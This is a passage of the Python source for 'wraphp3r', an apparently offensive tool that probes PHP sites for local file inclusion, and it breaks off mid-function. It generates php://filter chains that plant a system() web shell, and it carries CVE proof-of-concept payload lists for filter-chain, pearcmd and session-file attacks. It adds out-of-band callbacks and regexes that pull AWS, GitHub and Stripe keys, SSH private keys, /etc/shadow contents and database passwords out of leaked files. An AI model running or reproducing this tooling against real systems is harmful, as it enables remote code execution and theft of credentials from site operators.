#!/usr/bin/env python3

import requests
import argparse
import urllib.parse
import base64
import itertools
import time
import signal
import threading
import itertools as it
import random
import string
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import List, Generator, Optional, Dict, Tuple, Set
from dataclasses import dataclass, field
import warnings
from urllib.parse import urlparse, parse_qs, urljoin
import re
import os
import json
import math
import html
import hashlib
import subprocess
import shutil
from pathlib import Path


_PASSWD_PATTERNS = [
    re.compile(r'^[a-z_][a-z0-9_-]*:[x*!]:\d+:\d+:'),
    re.compile(r'^[a-z_][a-z0-9_-]*:\$[0-9]\$[a-zA-Z0-9./]+\$:'),
    re.compile(r'^[a-z_][a-z0-9_-]*:!?:\d+:\d+:'),
    re.compile(r'^[a-z_][a-z0-9_-]*:x:\d+:\d+:'),
    re.compile(r'^[a-z_][a-z0-9_-]*:\*:\d+:\d+:'),
    re.compile(r'^[a-z_][a-z0-9_-]*:[x*!]:\d+:'),
]

_PASSWD_LINE_MARKERS = (
    "root:x:", "root:*:", "root::", "daemon:x:", "www-data:x:",
    ":/bin/bash", ":/bin/sh", ":/sbin/nologin", ":/usr/sbin/",
    "nobody:x:", ":/home/",
)


class Banner:
    @staticmethod
    def show():
        print(
        """
\033[96m
     __                               _         ____    
 .--()°'.'      __ __ ___ _ __ _ _ __| |_  _ __|__ /_ _ 
'|, . ,'        \\ V  V / '_/ _` | '_ \\ ' \\| '_ \\|_ \\ '_|
 !_-(_\\          \\_/\\_/|_| \\__,_| .__/_||_| .__/___/_|  
                                |_|       |_|
\033[0m
        \033[93mwraphp3r v2.0.\033[0m
        \033[94mPHP Wrapper-based LFI Detection Tool\033[0m
        \033[95mAuthor: csshark\033[0m
        """
        )


class HTTPClient:
    def __init__(
        self,
        proxy: Optional[str] = None,
        follow_redirects: bool = False,
        verify_ssl: bool = True,
        cookies: Optional[Dict] = None,
        headers: Optional[Dict] = None,
        timeout: int = 10,
        user_agent: str = "wraphper/2.0.",
        max_retries: int = 2
    ):
        self.session = requests.Session()
        self.session.verify = verify_ssl
        self.follow_redirects = follow_redirects
        self.timeout = timeout
        self.max_retries = max_retries

        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

        default_headers = {"User-Agent": user_agent}
        if headers:
            default_headers.update(headers)
        self.session.headers.update(default_headers)

        if cookies:
            self.session.cookies.update(cookies)

    def _request(self, method: str, url: str, **kwargs) -> Optional[requests.Response]:
        kwargs.setdefault('timeout', self.timeout)
        kwargs.setdefault('allow_redirects', self.follow_redirects)
        for attempt in range(self.max_retries + 1):
            try:
                resp = self.session.request(method, url, **kwargs)
                if resp is not None and resp.status_code in (429, 403):
                    if attempt < self.max_retries:
                        time.sleep(1.0 * (2 ** attempt))
                        continue
                return resp
            except requests.RequestException:
                if attempt == self.max_retries:
                    return None
                time.sleep(0.5 * (2 ** attempt))
        return None

    def get(self, url: str, **kwargs) -> Optional[requests.Response]:
        return self._request('GET', url, **kwargs)

    def post(self, url: str, data: Optional[Dict] = None, body: Optional[str] = None,
             headers: Optional[Dict] = None, **kwargs) -> Optional[requests.Response]:
        req_kwargs = {}
        if body is not None:
            req_kwargs['data'] = body
            if headers:
                req_kwargs['headers'] = headers
        else:
            req_kwargs['data'] = data
        return self._request('POST', url, **req_kwargs, **kwargs)


class OOBClient:
    def __init__(self, provider: str = "interactsh", interactsh_binary: Optional[str] = None,
                 webhook_token: Optional[str] = None):
        self.provider = provider
        self.interactsh_binary = interactsh_binary or "interactsh-client"
        self.webhook_token = webhook_token
        self.session = requests.Session()
        self.session.headers.update({'User-Agent': 'wraphper/2.0.'})
        self.process: Optional[subprocess.Popen] = None
        self.domain: Optional[str] = None
        self.poll_url: Optional[str] = None
        self.interactions: List[Dict] = []
        self._ready = False

    def start(self) -> bool:
        if self.provider == "interactsh":
            return self._start_interactsh()
        elif self.provider == "webhook":
            return self._start_webhook()
        return False

    def _start_interactsh(self) -> bool:
        if not shutil.which(self.interactsh_binary):
            print("\033[93m[!] interactsh-client not found in PATH. OOB disabled.\033[0m")
            return False
        try:
            self.process = subprocess.Popen(
                [self.interactsh_binary, "-json", "-v"],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1,
            )
            import threading
            def _read():
                for line in self.process.stdout:
                    try:
                        data = json.loads(line)
                        if "domain" in data:
                            self.domain = data["domain"]
                            print(f"\033[96m[*] interactsh domain: {self.domain}\033[0m")
                            self._ready = True
                        if "full-id" in data:
                            self.interactions.append(data)
                    except Exception:
                        pass
            threading.Thread(target=_read, daemon=True).start()
            for _ in range(50):
                if self._ready:
                    break
                time.sleep(0.2)
            return self._ready
        except Exception as e:
            print(f"\033[91m[!] Failed to start interactsh: {e}\033[0m")
            return False

    def _start_webhook(self) -> bool:
        if not self.webhook_token:
            return False
        self.domain = f"{self.webhook_token}.webhook.site"
        self.poll_url = f"https://webhook.site/token/{self.webhook_token}/requests"
        self._ready = True
        print(f"\033[96m[*] webhook.site domain: {self.domain}\033[0m")
        return True

    def generate_payload(self) -> Optional[str]:
        if not self.domain:
            return None
        nonce = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
        if self.provider == "interactsh":
            return f"{nonce}.{self.domain}"
        return f"{nonce}.{self.domain}"

    def poll(self) -> List[Dict]:
        if self.provider == "webhook" and self.poll_url:
            try:
                r = self.session.get(self.poll_url, timeout=10)
                if r.status_code == 200:
                    data = r.json()
                    return data.get("data", [])
            except Exception:
                pass
        return self.interactions

    def stop(self):
        if self.process:
            self.process.terminate()
            try:
                self.process.wait(timeout=5)
            except Exception:
                self.process.kill()


class PHPFilterChainGenerator:
    def __init__(self, generator_path: Optional[str] = None):
        self.generator_path = generator_path or "php_filter_chain_generator.py"
        self._available = shutil.which(self.generator_path) is not None or os.path.isfile(self.generator_path)

    def is_available(self) -> bool:
        return self._available

    def generate(self, php_code: str) -> Optional[str]:
        if not self._available:
            return None
        try:
            result = subprocess.run(
                [sys.executable, self.generator_path, "--chain", php_code],
                capture_output=True, text=True, timeout=30
            )
            if result.returncode == 0 and result.stdout.strip():
                for line in result.stdout.strip().splitlines():
                    if "php://filter/" in line:
                        return line.strip()
        except Exception:
            pass
        return None

    def build_shell_payload(self, command: str = "id") -> Optional[str]:
        return self.generate(f"<?php system('{command}');?>")

    def build_webshell_payload(self, param: str = "c") -> Optional[str]:
        return self.generate(f"<?php system($_GET['{param}']);?>")


class CVEMapper:
    CVE_DATABASE: Dict[str, Dict] = {
        "CVE-2024-2961": {
            "name": "CNEXT – glibc iconv overflow via PHP filter chains",
            "types": ["LFI", "RCE"],
            "php_min": (7, 0, 0),
            "php_max": (8, 3, 7),
            "glibc_max": (2, 39),
            "severity": "critical",
            "description": (
                "PHP filter chains in convert.iconv causing heap overflow in glibc iconv. "
                "RCE. Requires glibc <= 2.39 i PHP 7.0.0–8.3.7."
            ),
            "poc_payloads": [
                "php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|"
                "convert.iconv.UTF8.UTF7|convert.iconv.L1.UCS-4LE/resource={PATH}",
                "php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|"
                "convert.iconv.UTF8.UTF7|convert.iconv.UTF8.UTF16|"
                "convert.iconv.WINDOWS-1252.UCS2|convert.iconv.UCS2.UTF8/resource={PATH}",
                "php://filter/convert.iconv.L1.UCS-4LE|convert.iconv.UTF8.CSISO2022KR|"
                "convert.base64-encode|convert.iconv.UTF8.UTF7/resource={PATH}",
                "php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|"
                "convert.iconv.UTF8.UTF7|convert.iconv.UTF8.UTF16LE|"
                "convert.iconv.UTF16LE.UTF8|convert.iconv.ISO-8859-1.UTF-8/resource={PATH}",
            ],
            "may_crash_phpfpm": True,
        },
        "CVE-2025-49132": {
            "name": "Pterodactyl Panel – LFI via pearcmd.php / filter chains",
            "types": ["LFI", "RCE"],
            "app": "pterodactyl",
            "app_version_max": (1, 11, 11),
            "severity": "high",
            "description": (
                "Pterodactyl Panel <1.11.11 – LFI to RCE via pearcmd.php "
                "(register_argc_argv=On) or filter chains PHP."
            ),
            "poc_payloads": [
                "/usr/local/lib/php/pearcmd.php",
                "/usr/share/php/pearcmd.php",
                "/usr/local/lib/php/pearcmd",
                "/usr/share/php/pearcmd",
                "/usr/local/lib/php/PEAR.php",
                "/app/vendor/pear/pear-core-minimal/src/PEAR.php",
                "php://filter/convert.base64-encode/resource=/usr/local/lib/php/pearcmd.php",
            ],
        },
        "CVE-2026-109618": {
            "name": "PHP2Shell – session.upload_progress heap UAF (Chain A: session + LFI)",
            "types": ["LFI", "RCE"],
            "php_ranges": [
                ((5, 4, 0), (8, 2, 34)),
                ((8, 3, 0), (8, 3, 35)),
                ((8, 4, 0), (8, 4, 26)),
                ((8, 5, 0), (8, 5, 11)),
            ],
            "severity": "critical",
            "description": (
                "Heap use-after-free w session.upload_progress. Chain A: code"
                "injection to session file -> LFI to /tmp/sess_<SID>."
            ),
            "poc_payloads": [
                "php://filter/convert.base64-encode/resource=/tmp/sess_{SID}",
                "php://filter/convert.base64-decode/resource=/tmp/sess_{SID}",
                "/tmp/sess_{SID}",
                "php://filter/string.rot13/resource=/tmp/sess_{SID}",
            ],
            "requires_sid": True,
        },
        "CVE-2026-109619": {
            "name": "PHP2Shell – stale global state UAF (LFI chain)",
            "types": ["LFI", "RCE"],
            "php_ranges": [
                ((5, 4, 0), (8, 2, 34)),
                ((8, 3, 0), (8, 3, 35)),
                ((8, 4, 0), (8, 4, 26)),
                ((8, 5, 0), (8, 5, 11)),
            ],
            "severity": "critical",
            "description": (
                "global state UAF. Requires LFI in app itself; similar to:"
                "CVE-2026-109618 (session injection + LFI)."
            ),
            "poc_payloads": [
                "/tmp/sess_{SID}",
                "php://filter/convert.base64-encode/resource=/tmp/sess_{SID}",
                "php://filter/convert.base64-decode/resource=/tmp/sess_{SID}",
            ],
            "requires_sid": True,
        },
        "CVE-2026-115560": {
            "name": "PHP2Shell – session serializer mismatch (session-file LFI)",
            "types": ["LFI", "RCE"],
            "php_ranges": [
                ((5, 4, 0), (8, 2, 34)),
                ((8, 3, 0), (8, 3, 35)),
                ((8, 4, 0), (8, 4, 26)),
                ((8, 5, 0), (8, 5, 11)),
            ],
            "severity": "critical",
            "description": (
                "desync of session.serialize_handler. Upload-progress uploads "
                "data in one format and read process in other. Required LFI."
            ),
            "poc_payloads": [
                "/tmp/sess_{SID}",
                "php://filter/convert.base64-encode/resource=/tmp/sess_{SID}",
                "php://filter/convert.base64-decode/resource=/tmp/sess_{SID}",
                "php://filter/string.strip_tags/resource=/tmp/sess_{SID}",
            ],
            "requires_sid": True,
        },
    }

    @staticmethod
    def parse_version(v) -> Optional[Tuple[int, ...]]:
        if v is None:
            return None
        if isinstance(v, tuple):
            return v
        m = re.search(r'(\d+)\.(\d+)(?:\.(\d+))?(?:[^\d]|$)', str(v))
        if not m:
            return None
        return tuple(int(x) for x in m.groups() if x is not None)

    @staticmethod
    def is_incomplete(v) -> bool:
        if v is None:
            return True
        if isinstance(v, tuple):
            return len(v) < 3
        return not re.search(r'\d+\.\d+\.\d+', str(v))

    @staticmethod
    def _pad(a: Tuple[int, ...], length: int) -> Tuple[int, ...]:
        return tuple(a) + (0,) * (length - len(a))

    @classmethod
    def version_le(cls, a, b) -> bool:
        a = cls.parse_version(a) if not isinstance(a, tuple) else a
        b = cls.parse_version(b) if not isinstance(b, tuple) else b
        if not a or not b:
            return False
        n = max(len(a), len(b))
        return cls._pad(a, n) <= cls._pad(b, n)

    @classmethod
    def version_ge(cls, a, b) -> bool:
        a = cls.parse_version(a) if not isinstance(a, tuple) else a
        b = cls.parse_version(b) if not isinstance(b, tuple) else b
        if not a or not b:
            return False
        n = max(len(a), len(b))
        return cls._pad(a, n) >= cls._pad(b, n)

    @classmethod
    def get_relevant_cves(
        cls,
        php_version: Optional[str] = None,
        glibc_version: Optional[str] = None,
        app: Optional[str] = None,
        app_version: Optional[str] = None,
    ) -> List[Dict]:
        php_v = cls.parse_version(php_version)
        glibc_v = cls.parse_version(glibc_version)
        app_v = cls.parse_version(app_version)
        results: List[Dict] = []

        for cve_id, info in cls.CVE_DATABASE.items():
            applicable = False

            if "php_ranges" in info and php_v:
                for lo, hi in info["php_ranges"]:
                    if cls.version_ge(php_v, lo) and cls.version_le(php_v, hi):
                        applicable = True
                        break

            if "php_min" in info and "php_max" in info and php_v:
                if cls.version_ge(php_v, info["php_min"]) and cls.version_le(php_v, info["php_max"]):
                    if "glibc_max" in info:
                        if glibc_v:
                            if cls.version_le(glibc_v, info["glibc_max"]):
                                applicable = True
                        else:
                            applicable = "possible"
                    else:
                        applicable = True

            if "app" in info and "app_version_max" in info:
                if app and info["app"].lower() in (app or "").lower():
                    if app_v and cls.version_le(app_v, info["app_version_max"]):
                        applicable = True

            if applicable:
                entry = dict(info)
                entry["cve_id"] = cve_id
                entry["applicable"] = applicable
                entry["incomplete_version"] = cls.is_incomplete(php_version)
                results.append(entry)

        return results


class ResponseNormalizer:
    @staticmethod
    def normalize(content: str, content_type: str = '') -> str:
        if not content:
            return ''
        if 'json' in content_type.lower():
            try:
                data = json.loads(content)
                return json.dumps(data, indent=2)
            except Exception:
                pass
        try:
            content = html.unescape(content)
        except Exception:
            pass
        return content


class SecretExtractor:
    PATTERNS = {
        "aws_access_key": re.compile(r'AKIA[0-9A-Z]{16}'),
        "aws_secret_key": re.compile(r'(?i)aws.{0,20}?[\'"]([0-9a-zA-Z/+]{40})[\'"]'),
        "google_api_key": re.compile(r'AIza[0-9A-Za-z\-_]{35}'),
        "github_token": re.compile(r'gh[pousr]_[A-Za-z0-9]{36,255}'),
        "slack_token": re.compile(r'xox[baprs]-[0-9A-Za-z\-]{10,120}'),
        "stripe_key": re.compile(r'(?:sk|pk)_(?:test|live)_[0-9a-zA-Z]{24,}'),
        "jwt": re.compile(r'eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+'),
        "private_key": re.compile(r'-----BEGIN (?:RSA |EC |DSA |OPENSSH |PGP )?PRIVATE KEY-----'),
        "password_assign": re.compile(r'(?i)(?:password|passwd|pwd|secret|token|apikey|api_key)\s*[=:]\s*[\'"]([^\'"]{6,})[\'"]'),
        "db_url": re.compile(r'(?:mysql|postgres|postgresql|mongodb|redis|amqp)://[^\s\'"]{8,}'),
        "env_var": re.compile(r'^([A-Z][A-Z0-9_]{2,})\s*=\s*(.+)$', re.MULTILINE),
        "ssh_key": re.compile(r'ssh-(?:rsa|dss|ed25519)\s+AAAA[0-9A-Za-z+/]{20,}'),
        "bearer_token": re.compile(r'(?i)Bearer\s+[A-Za-z0-9\-_\.=]{20,}'),
    }

    @staticmethod
    def extract(content: str, max_results: int = 20) -> Dict[str, List[str]]:
        findings: Dict[str, List[str]] = {}
        if not content:
            return findings
        for name, pat in SecretExtractor.PATTERNS.items():
            try:
                matches = pat.findall(content)
            except Exception:
                continue
            if not matches:
                continue
            cleaned = []
            for m in matches[:max_results]:
                if isinstance(m, tuple):
                    m = m[0] if m else ""
                if not m:
                    continue
                if len(m) > 300:
                    m = m[:300] + "..."
                cleaned.append(m)
            if cleaned:
                findings[name] = cleaned
        return findings


class ResponseAnalyzer:
    INDICATORS = {
        "root:x:0:0": {"type": "LFI", "confidence": 0.95},
        "root:*:0:0": {"type": "LFI", "confidence": 0.95},
        "daemon:x:1:1": {"type": "LFI", "confidence": 0.9},
        "bin:x:2:2": {"type": "LFI", "confidence": 0.9},
        "nobody:x:65534": {"type": "LFI", "confidence": 0.85},
        "carlos:x:": {"type": "LFI", "confidence": 0.95},
        "carlos:$": {"type": "LFI", "confidence": 0.9},
        "carlos:!": {"type": "LFI", "confidence": 0.9},
        "[fonts]": {"type": "LFI", "confidence": 0.9},
        "[extensions]": {"type": "LFI", "confidence": 0.9},
        "[mci extensions]": {"type": "LFI", "confidence": 0.9},
        "[files]": {"type": "LFI", "confidence": 0.85},
        "127.0.0.1": {"type": "LFI", "confidence": 0.7},
        "localhost": {"type": "LFI", "confidence": 0.7},
        "uid=": {"type": "RCE", "confidence": 0.95},
        "gid=": {"type": "RCE", "confidence": 0.95},
        "VULN": {"type": "RCE", "confidence": 0.8},
        "phpinfo()": {"type": "RCE", "confidence": 0.9},
        "PHP Version": {"type": "RCE", "confidence": 0.9},
        "Congratulations": {"type": "SUCCESS", "confidence": 1.0},
        "solved": {"type": "SUCCESS", "confidence": 1.0},
        "Volume Serial Number": {"type": "LFI", "confidence": 0.85},
        "[boot loader]": {"type": "LFI", "confidence": 0.85},
        "root::0:0": {"type": "LFI", "confidence": 0.8},
        "mysql:x:": {"type": "LFI", "confidence": 0.8},
        "www-data:x:": {"type": "LFI", "confidence": 0.8},
        "DOCUMENT_ROOT=": {"type": "ENV", "confidence": 0.7},
        "SERVER_ADMIN": {"type": "ENV", "confidence": 0.7},
        "ServerRoot": {"type": "LFI", "confidence": 0.75},
        "DocumentRoot": {"type": "LFI", "confidence": 0.75},
        "DB_PASSWORD": {"type": "LFI", "confidence": 0.9},
        "DB_USER": {"type": "LFI", "confidence": 0.9},
        "WP_DEBUG": {"type": "LFI", "confidence": 0.8},
        "AUTH_KEY": {"type": "LFI", "confidence": 0.85},
        "SECURE_AUTH_KEY": {"type": "LFI", "confidence": 0.85},
        "listen": {"type": "LFI", "confidence": 0.6},
        "ServerName": {"type": "LFI", "confidence": 0.6},
        "ServerAdmin": {"type": "LFI", "confidence": 0.6},
        "/bin/bash": {"type": "LFI", "confidence": 0.8},
        "/bin/sh": {"type": "LFI", "confidence": 0.8},
        "/usr/bin": {"type": "LFI", "confidence": 0.6},
        "APP_KEY=base64:": {"type": "LFI", "confidence": 0.95},
        "APP_ENV=": {"type": "LFI", "confidence": 0.9},
        "APP_DEBUG=": {"type": "LFI", "confidence": 0.9},
        "DATABASE_URL=": {"type": "LFI", "confidence": 0.95},
        "MAIL_PASSWORD=": {"type": "LFI", "confidence": 0.95},
        "SECRET_KEY=": {"type": "LFI", "confidence": 0.9},
        "AWS_ACCESS_KEY_ID=": {"type": "LFI", "confidence": 0.95},
        "AWS_SECRET_ACCESS_KEY=": {"type": "LFI", "confidence": 0.95},
        "BEGIN RSA PRIVATE KEY": {"type": "LFI", "confidence": 0.99},
        "BEGIN OPENSSH PRIVATE KEY": {"type": "LFI", "confidence": 0.99},
        "BEGIN PRIVATE KEY": {"type": "LFI", "confidence": 0.99},
        "AKIA": {"type": "LFI", "confidence": 0.85},
        "<config>": {"type": "LFI", "confidence": 0.8},
        "DB_CONNECTION=": {"type": "LFI", "confidence": 0.9},
        "JWT_SECRET=": {"type": "LFI", "confidence": 0.95},
        "STRIPE_SECRET_KEY=": {"type": "LFI", "confidence": 0.95},
        "GITHUB_TOKEN=": {"type": "LFI", "confidence": 0.9},
        "GOOGLE_APPLICATION_CREDENTIALS=": {"type": "LFI", "confidence": 0.9},
        "<php": {"type": "LFI", "confidence": 0.85},
        "<?php": {"type": "LFI", "confidence": 0.9},
    }

    ERROR_PATTERNS = [
        r"Warning:\s+include\(([^)]+)\)",
        r"Warning:\s+require\(([^)]+)\)",
        r"Warning:\s+include_once\(([^)]+)\)",
        r"Warning:\s+require_once\(([^)]+)\)",
        r"failed to open stream:\s+(.+?)\s+in",
        r"No such file or directory in (.+?) on line",
        r"open_basedir restriction in effect",
        r"Call to undefined function",
        r"Undefined variable",
        r"Cannot modify header information",
        r"PHP Warning:",
        r"PHP Notice:",
        r"PHP Fatal error:",
        r"Warning: file_get_contents",
        r"failed to open stream: No such file or directory",
        r"include\(([^)]+)\): failed to open stream",
        r"Allowed memory size of \d+ bytes exhausted",
        r"Maximum execution time of \d+ seconds exceeded",
    ]

    PHP_VERSION_PATTERNS = [
        re.compile(r'PHP/(\d+\.\d+(?:\.\d+)?)', re.IGNORECASE),
        re.compile(r'PHP\s+Version\s*[<>]?\s*(\d+\.\d+(?:\.\d+)?)', re.IGNORECASE),
        re.compile(r'PHP\s+v?(\d+\.\d+(?:\.\d+)?)', re.IGNORECASE),
        re.compile(r'X-Powered-By:\s*PHP/(\d+\.\d+(?:\.\d+)?)', re.IGNORECASE),
    ]

    GLIBC_VERSION_PATTERNS = [
        re.compile(r'glibc\s+(\d+\.\d+)', re.IGNORECASE),
        re.compile(r'GNU\s+C\s+Library\s+.*?(\d+\.\d+)', re.IGNORECASE),
        re.compile(r'GLIBC[_\s]+(\d+\.\d+)', re.IGNORECASE),
    ]

    @staticmethod
    def extract_php_version(content: str, headers: Optional[Dict] = None) -> Optional[str]:
        if headers:
            for h in ("X-Powered-By", "Server"):
                if h in headers:
                    m = re.search(r'PHP/(\d+\.\d+(?:\.\d+)?)', headers[h], re.IGNORECASE)
                    if m:
                        return m.group(1)
        if content:
            for pat in ResponseAnalyzer.PHP_VERSION_PATTERNS:
                m = pat.search(content)
                if m:
                    return m.group(1)
        return None

    @staticmethod
    def extract_glibc_version(content: str) -> Optional[str]:
        if not content:
            return None
        for pat in ResponseAnalyzer.GLIBC_VERSION_PATTERNS:
            m = pat.search(content)
            if m:
                return m.group(1)
        return None

    @staticmethod
    def extract_path_from_error(content: str) -> Optional[str]:
        for pattern in ResponseAnalyzer.ERROR_PATTERNS:
            match = re.search(pattern, content, re.IGNORECASE)
            if match:
                path = match.group(1) if match.lastindex else match.group(0)
                return path.strip()
        return None

    @staticmethod
    def extract_content_snippet(content: str, max_lines: int = 5, max_chars: int = 300) -> Optional[str]:
        if not content:
            return None
        lines = content.split('\n')
        relevant_lines = []
        for line in lines:
            line = line.strip()
            if not line:
                continue
            clean_line = re.sub(r'<[^>]+>', '', line).strip()
            if not clean_line:
                continue
            if any(pattern in clean_line for pattern in [
                'root:', 'daemon:', 'bin:', 'nobody:', 'www-data:', 'x:0:0', 'x:1:1', 'x:2:2',
                '127.0.0.1', 'localhost', 'Volume Serial', 'DB_PASSWORD', 'DB_USER', 'DB_NAME',
                'DB_HOST', 'AUTH_KEY', 'SECURE_AUTH', 'WP_HOME', 'uid=', 'gid=', 'PHP Version',
                '[', 'ServerRoot', 'DocumentRoot', 'DOCUMENT_ROOT', 'SERVER_ADMIN', 'carlos:',
                '/bin/bash', '/bin/sh', 'listen', 'ServerName', 'APP_KEY', 'APP_ENV', 'AWS_',
                'BEGIN', 'DATABASE_URL', 'JWT_SECRET', 'SECRET_KEY', 'PRIVATE KEY'
            ]):
                relevant_lines.append(clean_line)
            if len(relevant_lines) >= max_lines:
                break
        if relevant_lines:
            snippet = ' | '.join(relevant_lines)
            if len(snippet) > max_chars:
                snippet = snippet[:max_chars-3] + '...'
            return snippet
        for line in lines:
            clean_line = re.sub(r'<[^>]+>', '', line).strip()
            if clean_line and len(clean_line) > 10:
                return clean_line[:max_chars]
        return None

    @staticmethod
    def analyze_base64_content(content: str) -> Tuple[Optional[str], Optional[str]]:
        try:
            cleaned = ''.join(content.split())
            if len(cleaned) % 4 == 0 and len(cleaned) > 20:
                try:
                    decoded = base64.b64decode(cleaned).decode('utf-8', errors='ignore')
                    for pattern, info in ResponseAnalyzer.INDICATORS.items():
                        if pattern in decoded:
                            return f"{info['type']}(base64)", decoded
                except Exception:
                    pass
            b64_pattern = re.findall(r'[A-Za-z0-9+/]{20,}={0,2}', content)
            for match in b64_pattern:
                try:
                    decoded = base64.b64decode(match).decode('utf-8', errors='ignore')
                    for pattern, info in ResponseAnalyzer.INDICATORS.items():
                        if pattern in decoded:
                            return f"{info['type']}(base64)", decoded
                except Exception:
                    continue
        except Exception:
            pass
        return None, None

    @staticmethod
    def analyze_php_errors(content: str) -> Dict:
        errors = {}
        path = ResponseAnalyzer.extract_path_from_error(content)
        if path:
            errors['exposed_path'] = path
            errors['error_type'] = 'path_disclosure'
        abs_paths = re.findall(r'/(?:[a-zA-Z0-9._-]+/)*[a-zA-Z0-9._-]+\.php', content)
        if abs_paths:
            errors['absolute_paths'] = abs_paths
        doc_match = re.search(r'in\s+(/[\w/.-]+)', content)
        if doc_match:
            errors['possible_doc_root'] = doc_match.group(1)
        return errors

    @staticmethod
    def detect_unix_passwd_format(content: str, max_entries: int = 500) -> Tuple[bool, List[str]]:
        if not content:
            return False, []
        if not any(m in content for m in _PASSWD_LINE_MARKERS):
            return False, []
        text = re.sub(r'<br\s*/?>', '\n', content, flags=re.IGNORECASE)
        text = re.sub(r'<[^>]+>', '', text)
        found: List[str] = []
        for line in text.split('\n'):
            line = line.strip()
            if not line:
                continue
            for pat in _PASSWD_PATTERNS:
                if pat.match(line):
                    found.append(line)
                    break
            if len(found) >= max_entries:
                break
        return len(found) > 0, found

    @staticmethod
    def detect_php_defines(content: str) -> Tuple[bool, Dict]:
        defines = {}
        patterns = {
            r"define\s*\(\s*['\"](DB_PASSWORD|DB_USER|DB_NAME|DB_HOST|AUTH_KEY|SECURE_AUTH_KEY|LOGGED_IN_KEY|NONCE_KEY)['\"]\s*,\s*['\"]([^'\"]+)['\"]\s*\)": "wp_config",
            r"\$db_password\s*=\s*['\"]([^'\"]+)['\"]": "db_password",
            r"\$database_password\s*=\s*['\"]([^'\"]+)['\"]": "db_password",
        }
        for pattern, source in patterns.items():
            matches = re.findall(pattern, content, re.IGNORECASE)
            for match in matches:
                if isinstance(match, tuple):
                    key, val = match[0], match[1]
                else:
                    key, val = "password", match
                defines[key] = val
        return len(defines) > 0, defines

    @staticmethod
    def combine_confidence(indicators: List[Dict]) -> float:
        if not indicators:
            return 0.0
        by_type: Dict[str, float] = {}
        for ind in indicators:
            t = ind.get('type', 'UNKNOWN')
            c = ind.get('confidence', 0.5)
            if t not in by_type or c > by_type[t]:
                by_type[t] = c
        log_odds = 0.0
        for conf in by_type.values():
            conf = max(0.01, min(0.99, conf))
            log_odds += math.log(conf / (1 - conf))
        combined = 1 / (1 + math.exp(-log_odds))
        return min(0.999, combined)

    @staticmethod
    def is_echoed_payload(content: str, payload: str) -> bool:
        if not content or not payload:
            return False
        decoded = urllib.parse.unquote(payload)
        if decoded in content:
            return True
        if payload in content:
            return True
        cleaned = payload.replace("../", "").replace("..\\", "")
        if len(cleaned) > 8 and cleaned in content and "root:" not in content:
            return True
        return False

    @staticmethod
    def has_file_signature(content: str, target: str) -> Optional[bool]:
        if not content or not target:
            return None
        signatures = {
            "/etc/passwd": ["root:x:0:0", "root:*:0:0", "daemon:x:1:1", "nobody:x:"],
            "/etc/shadow": ["root:$", "root:*:", "root:!:"],
            "/etc/group": ["root:x:0:", "daemon:x:1:"],
            "/etc/hosts": ["127.0.0.1", "localhost"],
            "/etc/hostname": [],
            "/etc/issue": ["Ubuntu", "Debian", "CentOS", "Linux"],
            "/proc/self/environ": ["PATH=", "HOME="],
            "/proc/version": ["Linux version"],
            "win.ini": ["[fonts]", "[extensions]", "[mci extensions]"],
            "/win.ini": ["[fonts]", "[extensions]"],
            ".env": ["APP_KEY=", "APP_ENV=", "DB_", "SECRET"],
            "wp-config.php": ["DB_PASSWORD", "AUTH_KEY", "table_prefix"],
            "config.php": ["password", "db_", "database"],
            ".ssh/id_rsa": ["BEGIN RSA PRIVATE KEY", "BEGIN OPENSSH PRIVATE KEY"],
            ".bash_history": ["cd ", "ls ", "sudo "],
            "id_rsa": ["BEGIN RSA", "BEGIN OPENSSH"],
        }
        matched_any = False
        for sig_target, sigs in signatures.items():
            if sig_target in target or target.endswith(sig_target):
                matched_any = True
                if not sigs:
                    if len(content) > 10:
                        return True
                elif any(s in content for s in sigs):
                    return True
        if matched_any:
            return False
        return None

    @staticmethod
    def analyze(content: str, response_headers: Dict = None, baseline: Dict = None,
                status_code: int = 200, payload: str = "", target: str = "") -> Dict:
        result = {
            'vulnerability_type': None,
            'confidence': 0.0,
            'details': {},
            'indicators_found': [],
            'content_snippet': None,
            'is_baseline_deviation': False,
            'is_echo': False,
            'has_signature': None,
        }
        if not content and status_code not in (500, 502, 503):
            return result

        content_type = response_headers.get('Content-Type', '') if response_headers else ''
        normalized = ResponseNormalizer.normalize(content or '', content_type)

        if payload and ResponseAnalyzer.is_echoed_payload(normalized, payload):
            result['is_echo'] = True
            return result

        indicators = []
        for pattern, info in ResponseAnalyzer.INDICATORS.items():
            if pattern in normalized:
                indicators.append({'pattern': pattern, 'type': info['type'], 'confidence': info['confidence']})
                result['indicators_found'].append({'pattern': pattern, 'type': info['type'], 'confidence': info['confidence']})

        is_passwd, passwd_lines = ResponseAnalyzer.detect_unix_passwd_format(normalized)
        if is_passwd:
            indicators.append({'pattern': 'unix_passwd_format', 'type': 'LFI', 'confidence': 0.95})
            result['indicators_found'].append({'pattern': 'unix_passwd_format', 'type': 'LFI', 'confidence': 0.95})
            result['details']['passwd_lines'] = passwd_lines
            result['details']['passwd_count'] = len(passwd_lines)
            if not result['content_snippet']:
                if len(passwd_lines) > 5:
                    preview = ' | '.join(passwd_lines[:5])
                    result['content_snippet'] = f"{preview} | ... (+{len(passwd_lines) - 5} more entries)"
                else:
                    result['content_snippet'] = ' | '.join(passwd_lines)

        has_defines, defines = ResponseAnalyzer.detect_php_defines(normalized)
        if has_defines:
            indicators.append({'pattern': 'php_config_defines', 'type': 'LFI', 'confidence': 0.9})
            result['indicators_found'].append({'pattern': 'php_config_defines', 'type': 'LFI', 'confidence': 0.9})
            result['details']['php_defines'] = defines
            if not result['content_snippet']:
                result['content_snippet'] = ', '.join([f"{k}={v}" for k, v in list(defines.items())[:2]])

        vuln_type, decoded = ResponseAnalyzer.analyze_base64_content(normalized)
        if vuln_type:
            indicators.append({'pattern': 'base64_decoded', 'type': vuln_type, 'confidence': 0.8})
            result['indicators_found'].append({'pattern': 'base64_decoded', 'type': vuln_type, 'confidence': 0.8})
            result['details']['base64_decoded'] = decoded[:500]
            if not result['content_snippet']:
